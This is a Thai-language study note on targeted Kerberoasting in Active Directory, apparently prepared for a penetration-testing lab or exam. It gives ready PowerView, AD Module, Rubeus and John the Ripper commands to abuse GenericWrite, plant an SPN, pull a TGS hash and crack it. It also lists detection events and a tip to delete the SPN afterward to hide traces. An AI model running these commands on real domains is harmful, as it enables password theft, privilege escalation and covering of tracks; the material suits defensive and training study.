## 🎯 อยู่ที่ขั้นตอนไหน (Attack Phase)

- **Domain Privilege Escalation** — ใช้สิทธิ์ GenericWrite บน user ธรรมดา ตั้ง SPN ให้กลายเป็น service account แล้ว Kerberoast เอา password มา

---

## 🔑 เงื่อนไขที่ต้องมี (Prerequisites)

- สิทธิ์ที่ต้องมี: **GenericWrite หรือ GenericAll** บน user account ใดๆ
- เครื่องมือที่ต้องมี: **PowerView**, **Rubeus**, **John the Ripper**
- ข้อมูลที่ต้องรู้ล่วงหน้า:
    - ชื่อ user ที่เรามีสิทธิ์ GenericWrite เช่น `support1user`
    - SPN ที่จะตั้ง ต้อง unique ในทั้ง forest เช่น `dcorp/whatever1`

---

## ⚔️ คำสั่งโจมตี (Attack Command)

วิธีที่ 1: **หา user ที่มีสิทธิ์ GenericWrite + เช็ค SPN**

```powershell
# หาว่าเรามีสิทธิ์ GenericWrite บน user ไหนบ้าง
Find-InterestingDomainAcl -ResolveGUIDs | `
?{$_.IdentityReferenceName -match "RDPUsers"}

# เช็คว่า user นั้นมี SPN อยู่แล้วมั้ย
Get-DomainUser -Identity support1user | `
select serviceprincipalname

# หรือใช้ AD Module
Get-ADUser -Identity support1user `
-Properties ServicePrincipalName | `
select ServicePrincipalName
```

วิธีที่ 2: **ตั้ง SPN + Kerberoast + Crack**

```powershell
# ตั้ง SPN ให้ user (ต้อง unique ในทั้ง forest)
Set-DomainObject -Identity support1user `
-Set @{serviceprincipalname='dcorp/whatever1'}

# หรือใช้ AD Module
Set-ADUser -Identity support1user `
-ServicePrincipalNames @{Add='dcorp/whatever1'}

# Kerberoast user นั้นเลย
Rubeus.exe kerberoast /outfile:targetedhashes.txt

# Crack offline
john.exe --wordlist=C:\AD\Tools\kerberoast\10k-worst-pass.txt `
C:\AD\Tools\targetedhashes.txt
```

---

## ✅ ผลลัพธ์ที่ได้ (What You Get)

- ได้ TGS ticket ของ user ที่เราตั้ง SPN ให้
- crack สำเร็จ → ได้ **plaintext password** ของ user นั้นมา
- ถ้า user นั้นมีสิทธิ์สูง → escalate ต่อได้ทันที

---

## ➡️ ขั้นต่อไป (Next Step / Attack Path)

- ใช้ password ที่ crack ได้ไป **Lateral Movement** เข้าเครื่องอื่น
- ถ้า user นั้นเป็น local admin บนเครื่องไหน → เข้าไปทำ **Credential Extraction** ต่อ

---

## 🛡️ ร่องรอยที่ทิ้งไว้ (Detection Notes)

- Event **4769** — Kerberos TGS requested (encryption type 0x17 = RC4 คือ red flag)
- Event **4738** — User account ถูกแก้ไข (SPN ถูกเพิ่ม)
- user ธรรมดาที่กะทันหันมี SPN ติดอยู่ → ผิดปกติมาก

---

## 💡 จุดที่ต้องระวัง / คำถามที่ชอบออกสอบ

- ต้องมี **GenericWrite หรือ GenericAll** บน user ถึงจะตั้ง SPN ได้
- SPN ที่ตั้งต้อง **unique ทั้ง forest** ถ้าซ้ำจะ error ทันที
- ต่างจาก Kerberoasting ปกติตรงที่ **เราสร้าง target เองได้** ไม่ต้องรอให้มี service account อยู่แล้ว
- หลัง crack เสร็จควร **ลบ SPN ออก** เพื่อลดร่องรอย